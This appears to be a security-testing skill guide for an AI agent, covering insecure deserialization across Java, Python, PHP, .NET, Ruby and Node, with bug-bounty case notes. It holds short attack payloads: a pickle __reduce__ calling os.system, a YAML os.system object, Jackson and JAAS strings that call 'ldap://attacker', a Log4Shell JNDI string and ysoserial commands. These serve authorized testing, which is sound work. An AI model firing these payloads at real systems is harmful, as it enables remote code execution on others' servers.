---
name: insecure-deserialization
description: Insecure deserialization testing for Java, Python, PHP, .NET, Ruby, and Node.js covering gadget chains, type confusion, and safe validation
---

# Insecure Deserialization

Insecure deserialization passes attacker-controlled byte streams or structured blobs to language-native unmarshal functions, enabling remote code execution, authentication bypass, and logic manipulation through magic methods and gadget chains. Test any endpoint accepting serialized objects, session blobs, or opaque binary tokens.

## Attack Surface

**Formats**
- Java: Java native serialization, XStream, JSON → object mappers (Jackson, Fastjson), YAML (SnakeYAML), Hessian/Burlap, Kryo
- Python: `pickle`, `yaml.load` (unsafe), `marshal`, shelve
- PHP: `unserialize()`, Phar deserialization
- .NET: `BinaryFormatter`, `Json.NET TypeNameHandling`, ViewState
- Ruby: `Marshal.load`, YAML.load
- Node.js: `node-serialize`, `unserialize.js` (less common; see prototype_pollution for merge bugs)

**Transports and Containers**
- Java RMI/JMX, HTTP/RPC endpoints, messaging protocols, queues, signed wrappers, and product-specific binary envelopes can carry one or more formats above

**Input Locations**
- Cookies, session tokens, hidden form fields
- API parameters (`data`, `state`, `object`, base64 blobs)
- Message queues, WebSocket binary frames, file uploads
- Cache entries, database columns storing serialized objects

## Reconnaissance

**Detection Signals**
- Base64 blobs starting with magic bytes:
  - Java: `ac ed 00 05` (hex `rO0` base64)
  - PHP: `O:`, `a:`, `s:` prefixes after decode
  - .NET BinaryFormatter: starts with `00 01 00 00 00 ff ff ff ff`
- `Content-Type` with binary or custom serialization
- Framework indicators: Java apps with Spring, Struts, JSF; PHP with Symfony sessions

**White-Box Indicators**
```
pickle.loads    unserialize(    ObjectInputStream    BinaryFormatter
yaml.load       readObject(     TypeNameHandling    Marshal.load
```

## Key Vulnerabilities

### Java Deserialization

**Gadget Chains**
- Commons Collections, Commons BeanUtils, Spring, Groovy, Rome, JDK-only chains (varies by classpath)
- Tools: ysoserial (authorized testing only), manual chain selection by classpath

**Test Flow**
1. Confirm deserialization sink (HTTP param, cookie, RMI, JMX if exposed)
2. Fingerprint library versions from errors, headers, or bundled libs
3. Generate gadget payload for available chain; expect DNS/HTTP callback or command execution

**Jackson / JSON Typing**
```json
["com.sun.rowset.JdbcRowSetImpl", {"dataSourceName":"ldap://attacker/o", "autoCommit":true}]
```
When `enableDefaultTyping` or `@JsonTypeInfo` allows attacker-chosen types.

**JNDI Pivots from Object Construction**

JNDI injection is not itself a serialization format. It becomes part of this workflow when an attacker-selected type, setter, or gadget performs `Context.lookup()` during object construction or property population. `JdbcRowSetImpl` and some historical polymorphic JSON chains are examples; Log4j lookups reach JNDI through a different input path and should not be classified as deserialization.

- Trace fields such as `dataSourceName`, `jndiName`, and `namingURL` into the exact lookup API and provider.
- Record the accepted schemes/provider factories (`ldap`, `ldaps`, `rmi`, DNS URL context, or application-specific naming providers). A `dns://` value is not a universal oracle; it works only when the relevant DNS provider and lookup path are present.
- Separate network lookup, remote object/reference processing, serialized LDAP attributes, remote codebase loading, and local object-factory invocation. Each is a different capability with different runtime controls.
- JEP 290 filters incoming Java serialization graphs; it does not disable JNDI remote codebase loading. JNDI providers gained separate remote-class-loading and serialized-data controls across JDK updates, and current JDKs disable remote code downloading by default. Record the exact JDK build and relevant provider properties instead of using a single “modern Java” rule.
- When remote class loading is unavailable, test whether the returned reference can reach a compatible **local** `ObjectFactory`, bean-property path, expression engine, script engine, or other class already present. Confirm exact class names, versions, module access, and trigger methods from the deployed classpath.

**Hessian / Burlap**
- Binary RPC formats deserialized by `HessianInput`/`Hessian2Input`. Attacker object graphs reach gadgets even though it is not native Java serialization.
- Treat serializer version, allowed type metadata, constructors/setters invoked, collection/comparator behavior, and classpath as independent prerequisites.
- Pair `semantic_confusion` when a proxy or route policy is expected to make the RPC endpoint unreachable.
- Inspect the exact deployed libraries rather than relying on generic gadget labels; similar-looking Spring, Resin, Tomcat, XBean, EL, or Groovy classes are not interchangeable.

### Python Pickle

**Model checkpoints:** `torch.load(..., weights_only=True)` does not rule out parser/storage memory corruption. Resolve the installed loader build and check current upstream advisories/backports before trusting that flag. Trace untrusted checkpoints through the exact loader and inspect safe-global allowlists ([example advisory](https://github.com/pytorch/pytorch/security/advisories/GHSA-63cw-57p8-fm3p)).

Pickle executes arbitrary code during unpickling by design:
```python
import pickle, os, base64
class Exploit:
    def __reduce__(self):
        return (os.system, ('id',))
# base64 encode pickle.dumps(Exploit()) and send as cookie/param
```

**YAML**
```yaml
!!python/object/apply:os.system ['id']
```
When `yaml.load` used instead of `yaml.safe_load`.

### PHP unserialize()

**Object Injection**
- Magic methods: `__wakeup`, `__destruct`, `__toString`, `__call`
- POP chains through framework classes (Laravel, Symfony, WordPress plugins)

**Phar Deserialization**
- Trace `phar://` file operations and explicit `Phar::getMetadata()` / `PharFileInfo::getMetadata()` calls. Verify the installed PHP version's metadata-deserialization behavior and `allowed_classes` handling from source/docs; archive opening alone does not establish a deserialization sink ([migration reference](https://www.php.net/manual/en/migration80.incompatible.php#migration80.incompatible.phar)).

### .NET Deserialization

**BinaryFormatter / LosFormatter**
- Never safe on untrusted input; full RCE with known gadget chains (ysoserial.net)

Inspect the target framework and resolved serialization packages to establish whether `BinaryFormatter` executes, throws, or is restored through a compatibility package. Check the matching runtime documentation before choosing gadget chains; `LosFormatter` and other serializers are separate surfaces ([Microsoft guide](https://learn.microsoft.com/en-us/dotnet/standard/serialization/binaryformatter-migration-guide/)).

**Json.NET**
```json
{"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework", ...}
```
When `TypeNameHandling` != `None`.

**ViewState**
- MAC disabled or weak machine keys → forge deserialized view state

### Ruby Marshal

- `Marshal.load` on user input → gadget chains in Rails/Devise versions (context-dependent)

## Advanced Techniques

**Signed Blob Bypass**
- If HMAC/signing uses weak secret or algorithm confusion, forge serialized payload
- Strip signature and test unsigned code paths
- Length extension on MAC if applicable (older custom schemes)

**Second-Order Deserialization**
- Store serialized blob in profile/import; trigger on admin export, cache warm, or batch job

**Compression Wrappers**
- Gzip/base64 nested encoding bypassing naive WAF inspection

## Testing Methodology

1. **Find sinks** — Locate decode/unmarshal calls on user-influenced data
2. **Confirm format** — Magic bytes, error stack traces, framework fingerprint
3. **Safe oracle** — DNS/HTTP OAST callback or sleep/ping before full RCE PoC
4. **Gadget selection** — Match classpath/runtime version to available chains
5. **Minimal PoC** — Demonstrate code execution or critical logic bypass with least destructive command
6. **Session/cookie focus** — Deserialize server-side session stores (Java, PHP) early

## False Positives

- Base64 data is encrypted or signed with verified HMAC before deserialization
- Only primitive types deserialized (whitelist schema, no polymorphic types)
- `pickle`/`Marshal` not used; JSON parsed to dict without object instantiation
- Deserialization in isolated sandbox with no network/exec primitives (verify thoroughly)
- Error mentions serialization class but input is never passed to unmarshal (dead code path)

## Bypass Methods

- Encoding layers: base64 → gzip → serialize
- Alternative parameters storing same session (`session`, `session_backup`, `state`)
- Switch content-type or parameter location (GET vs POST vs cookie)
- Type confusion: JSON array vs object hitting different deserializer branches
- Unicode/UTF-7 smuggling in PHP serialized strings (legacy contexts)

## Pro Tips

1. Always fingerprint versions before firing ysoserial — wrong chain wastes time and noise
2. Start with DNS/HTTP callback gadgets before command execution in production-like targets
3. Check cookies named `JSESSIONID` alternatives, `.ASPXAUTH`, `laravel_session`, custom tokens
4. In white-box, trace from `readObject`/`unserialize`/`pickle.loads` backward to source
5. ViewState MAC off is still common on legacy ASP.NET — test early on `.aspx` apps
6. Model JNDI lookup, reference/object processing, remote codebase loading, and local factory invocation as separate stages
7. A "blocked" enterprise deserialization endpoint may still be reachable through a proxy/path-normalization mismatch — pair `semantic_confusion`

## Tooling

Payload generation is the practitioner's core tool here. In the sandbox: `ysoserial` (wrapper on `PATH`, Java included), **interactsh-client** (OAST), and the `phpggc` source in `/opt/phpggc` — there is no `php-cli`, so read the chain's `chain.php`/`gadgets.php` in `/opt/phpggc/gadgetchains/<Framework>/` and hand-build the serialized string in Python (format `O:<len>:"<Class>":<n>:{s:<len>:"<prop>";...}`; protected props are `\0*\0name`, private `\0Class\0name`). No ysoserial.net (no .NET runtime).

| Tool | Language / format | Use |
|------|-------------------|-----|
| **ysoserial** (frohoff) | Java native | Gadget-chain payloads: `CommonsCollections1-7`, `Groovy1`, `Spring1/2`, and `URLDNS` for a safe no-exec DNS oracle. Needs a JRE. |
| **phpggc** (ambionics) | PHP `unserialize` / Phar | Framework POP chains (Laravel, Symfony, WordPress, Drupal, Monolog). Needs `php-cli`. |
| **ysoserial.net** | .NET `BinaryFormatter` / Json.NET | Windows/.NET gadget payloads. Needs .NET/mono — usually out of scope in a Linux sandbox. |
| **marshalsec** | Java Hessian/Burlap, Kryo, JSON, and JNDI reference tooling | Use only from a reviewed, pinned upstream commit when a non-native Java marshaller requires it. Check upstream release status and bundled gadget dependencies before selecting a commit; do not treat it as a globally installed default tool. |

```
# Java: prove the sink with a no-exec DNS oracle BEFORE any RCE chain
# (start `interactsh-client -v` in another shell and copy its <id>.oast.fun host)
ysoserial URLDNS "http://jdeser.<id>.oast.fun" | base64 -w0

# PHP: list the chains for the fingerprinted framework, then hand-build (no php-cli)
ls /opt/phpggc/gadgetchains/Laravel/RCE/
```

Confirm the sink with a callback (`URLDNS` / interactsh OAST) before firing a command-exec chain, and match the chain to the fingerprinted library version — the wrong chain just adds noise.

## Probe → signal (quick)

| Where | Fingerprint | Safe probe | Signal |
|---|---|---|---|
| Java | `rO0AB` (base64) / `ac ed 00 05` bytes in cookies, params, bodies; `application/x-java-serialized-object` | `ysoserial URLDNS http://<id>.oast` | DNS callback — deserialization proven without code execution |
| .NET | `AAEAAAD/////` (BinaryFormatter), `__VIEWSTATE`, `"$type":` in JSON (Json.NET `TypeNameHandling`) | ysoserial.net `ObjectDataProvider` with `nslookup` (off-target generation) / `badsecrets` for ViewState | callback |
| PHP | `O:8:"stdClass":` / `a:2:{` in cookies/params; `phar://` reachable file ops | `phpggc` chain for the framework with a DNS/sleep command | callback / delay |
| Python | base64 pickle (`gASV`), `yaml.load` on input, `jsonpickle` | pickle `__reduce__` calling `os.system('nslookup ...')` | callback |
| Ruby | `BAhb` (Marshal base64), YAML | universal gadget for the Ruby version | callback |
| Node | `node-serialize` `_$$ND_FUNC$$_` | IIFE with a DNS lookup | callback |

Chain selection and adaptation: `exploitation/deserialization_gadgets`.

## Real-world patterns

`search_disclosed_reports(query="deserialization <language>", vuln_class="deserialization")`:

- Automattic #403083 — Phar deserialization in WooCommerce's CSV importer.
- RubyGems #274990 — remote code execution on rubygems.org ($1,500).
- Liberapay #2467232 — unsafe YAML load leading to RCE.
- Apache Tomcat CVE-2025-24813 (Internet Bug Bounty #3031518) — partial PUT + session deserialization.

## Proof standard (Baz)

- Out-of-band proof first (URLDNS/DNS callback with a unique token), then — only if the program permits — one harmless command marker.
- The encoded payload, the exact injection point (cookie, parameter, header), the library/version and gadget chain name.

## Triage reality

- A serialized blob alone is not a finding; signed/encrypted blobs you can't forge are not exploitable without the key.
- Proven deserialization of attacker data is high; RCE is critical.
- **Config properties that load JNDI.** Aiven's Kafka Connect accepted `database.history.producer.sasl.jaas.config=com.sun.security.auth.module.JndiLoginModule required user.provider.url="ldap://attacker" useFirstPass="true" serviceName="x" debug="true" group.provider.url="xxx";`, and the LDAP reply was deserialized (#1529790, $5k). Any managed-service connector or client config that accepts JAAS or JDBC properties is a sink.
- **Sink hidden behind a scripting layer.** 8x8's automation builder exposed Newtonsoft objects through the Jint JS engine; setting `TypeNameHandling` on a serializer reached `Process` (#3861550, $3k). Low-code or template engines that hand host objects to user scripts are worth probing for serializer settings.
- **Phar through file-path parameters.** A phar polyglot uploaded as a `.jpg`, then a CSV importer `file` param set to `phar://...` triggered the unserialize (WooCommerce #403083). Concrete CMS did the same through `is_dir()` and `file_exists()` on a `logFile` param, passing the `.log` extension check by naming the upload `phar.log` (#921288, #1063039). Any `file_exists`/`is_dir`/`fopen` on user input counts.
- **Gadgets in plugins, not core.** Nextcloud's base64 PHP-serialized cookie `nc_form_fields` reached a Monolog `FingersCrossedHandler` chain through an installed WordPress plugin (#2248328). Fingerprint plugins and vendor dirs before concluding no chain exists.
- **Second parser in the same package.** RubyGems patched spec YAML with `safe_load`, but `checksums.yaml.gz` was still read with `YAML.load`, giving Marshal RCE (#274990, $1.5k). After a fix, look for sibling files in an archive that go through another loader.
- **Fix bypass by header vector.** Sitecore's `ThumbnailsAccessToken` header fed BinaryFormatter (#3090123); Acronis Log4Shell was classed as deserialization after `${jndi:ldap://x.<oast>/a}` was sprayed into every header ($1k).
- **Telerik RadAsyncUpload.** `Telerik.Web.UI.WebResource.axd?type=rau` answering "RadAsyncUpload handler is registered succesfully" means upload (CVE-2017-11317) plus deserialization (CVE-2019-18935); brute the crypto version, expect the server to append `.tmp` to your file name, and prove it with a sleep DLL rather than a shell (DoD x3).
- **PeopleSoft and BlazeDS fast checks.** PeopleSoft `/monitor/<SITE>` accepts a ysoserial URLDNS body via `--data-binary` (CVE-2017-10366, DoD x4). BlazeDS `/messagebroker/amf` with `Content-Type: application/x-amf` and a UnicastRef payload called back (#728614); send a control request with a plain host in the body to rule out false positives.
- **Tomcat partial PUT.** CVE-2025-24813: a `Content-Range` PUT writes a session file into the file session store, then `JSESSIONID=.<name>` loads it (IBB, $4.3k). Check default servlet write access and file-based session persistence.
- **Chain through cache, queue or DB writes.** Liberapay stored pickle in a DB column, so a SQLi became RCE (#361341); Rails `raw: true` Marshal cache (#413388) and GitHub's svnbridge memcached reached via SSRF (#1593913) are the same shape. Any primitive that writes into a store with a pickle/Marshal consumer is a chain, even when direct input is signed.
- **Less common parsers.** SnakeYAML in Kubernetes Java client ($1k) and Hyperledger SDK ($200), Revive Adserver XML-RPC `unserialize` params, Ruby XMLRPC `___class___` structs, Bundler Marshal responses from a malicious server, PayPal Android JSON wrapper instantiating arbitrary classes, Airflow XCom pickling when `enable_xcom_pickling=False` is bypassed. Client-side and mobile deserializers count when the server is attacker-influenced.
- **Exposed JMX or RMI ports** on a host an attacker can reach are a sink on their own; one report was only $100 because the dangling IP was not the program's (Basecamp).
